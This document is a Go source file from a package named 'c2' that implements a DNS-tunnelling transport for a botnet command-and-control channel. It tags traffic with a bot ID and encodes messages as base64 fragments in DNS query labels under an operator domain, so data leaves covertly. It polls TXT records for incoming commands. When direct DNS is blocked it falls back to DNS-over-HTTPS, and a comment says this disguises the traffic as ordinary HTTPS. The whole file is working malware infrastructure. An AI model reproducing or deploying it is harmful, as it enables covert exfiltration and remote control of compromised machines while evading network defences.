package c2

import (
	"bufio"
	"bytes"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"strings"
	"sync"
	"time"

	"github.com/miekg/dns"
)

type DNSLayer struct {
	botID     string
	domain    string
	server    string
	client    *dns.Client
	mu        sync.Mutex
	connected bool
	recvCh    chan *Message
}

func NewDNSLayer(botID, domain string) *DNSLayer {
	return &DNSLayer{
		botID:  botID,
		domain: domain,
		server: detectDNSServer(),
		client: &dns.Client{Timeout: 10 * time.Second},
		recvCh: make(chan *Message, 64),
	}
}

// detectDNSServer reads the system resolver from /etc/resolv.conf.
// Falls back to 8.8.8.8:53 when nothing else is found.
func detectDNSServer() string {
	f, err := os.Open("/etc/resolv.conf")
	if err != nil {
		return "8.8.8.8:53"
	}
	defer f.Close()
	sc := bufio.NewScanner(f)
	for sc.Scan() {
		line := strings.TrimSpace(sc.Text())
		if strings.HasPrefix(line, "nameserver ") {
			ns := strings.TrimSpace(strings.TrimPrefix(line, "nameserver "))
			if ns != "" && ns != "127.0.0.53" {
				return ns + ":53"
			}
		}
	}
	return "8.8.8.8:53"
}

func (d *DNSLayer) Name() string { return "dns" }

func (d *DNSLayer) Connect() error {
	d.mu.Lock()
	defer d.mu.Unlock()
	d.connected = true

	sub := fmt.Sprintf("%s.r.%s", d.botID[:8], d.domain)
	m := new(dns.Msg)
	m.SetQuestion(sub+".", dns.TypeTXT)
	d.client.Exchange(m, d.server)
	return nil
}

func (d *DNSLayer) Send(msg *Message) error {
	d.mu.Lock()
	defer d.mu.Unlock()
	if !d.connected {
		return fmt.Errorf("dns not connected")
	}

	data, _ := json.Marshal(msg)
	encoded := base64.RawURLEncoding.EncodeToString(data)

	// RFC 1035: max label = 63 bytes, max FQDN = 253 bytes.
	// Fragment across multiple queries when the payload is too large.
	parts := splitDNSStr(encoded, 63)
	msgID := fmt.Sprintf("%x", time.Now().UnixNano()%0xFFFF)
	total := len(parts)

	for i, part := range parts {
		// Header: botID.msgID.seq.total.part.d.domain
		sub := fmt.Sprintf("%s.%s.%d.%d.%s.d.%s",
			d.botID[:8], msgID, i, total, part, d.domain)
		m := new(dns.Msg)
		m.SetQuestion(sub+".", dns.TypeTXT)
		if _, _, err := d.client.Exchange(m, d.server); err != nil {
			// Fallback: try DoH
			d.sendDoH(m)
		}
	}
	return nil
}

// sendDoH sends a DNS query over HTTPS (Cloudflare) as a fallback when
// direct UDP is blocked. Looks like normal HTTPS traffic on port 443.
func (d *DNSLayer) sendDoH(m *dns.Msg) (*dns.Msg, error) {
	wire, err := m.Pack()
	if err != nil {
		return nil, err
	}
	req, err := http.NewRequest("POST", "https://cloudflare-dns.com/dns-query",
		bytes.NewReader(wire))
	if err != nil {
		return nil, err
	}
	req.Header.Set("Content-Type", "application/dns-message")
	req.Header.Set("Accept", "application/dns-message")

	client := &http.Client{Timeout: 10 * time.Second}
	resp, err := client.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return nil, err
	}
	reply := new(dns.Msg)
	if err := reply.Unpack(body); err != nil {
		return nil, err
	}
	return reply, nil
}

func (d *DNSLayer) Receive() (*Message, error) {
	select {
	case msg := <-d.recvCh:
		return msg, nil
	case <-time.After(15 * time.Second):
		d.poll()
		return nil, fmt.Errorf("retry")
	}
}

func (d *DNSLayer) poll() {
	sub := fmt.Sprintf("%s.t.%s", d.botID[:8], d.domain)
	m := new(dns.Msg)
	m.SetQuestion(sub+".", dns.TypeTXT)

	resp, _, err := d.client.Exchange(m, d.server)
	if err != nil {
		// Fallback to DoH
		resp, err = d.sendDoH(m)
		if err != nil {
			return
		}
	}
	for _, a := range resp.Answer {
		if txt, ok := a.(*dns.TXT); ok {
			for _, t := range txt.Txt {
				data, err := base64.RawURLEncoding.DecodeString(t)
				if err != nil {
					continue
				}
				var msg Message
				if json.Unmarshal(data, &msg) == nil {
					select {
					case d.recvCh <- &msg:
					default:
					}
				}
			}
		}
	}
}

func (d *DNSLayer) Close() error {
	d.mu.Lock()
	defer d.mu.Unlock()
	d.connected = false
	return nil
}

func (d *DNSLayer) IsConnected() bool {
	d.mu.Lock()
	defer d.mu.Unlock()
	return d.connected
}

func splitDNSStr(s string, n int) []string {
	var parts []string
	for i := 0; i < len(s); i += n {
		end := i + n
		if end > len(s) {
			end = len(s)
		}
		parts = append(parts, s[i:end])
	}
	return parts
}
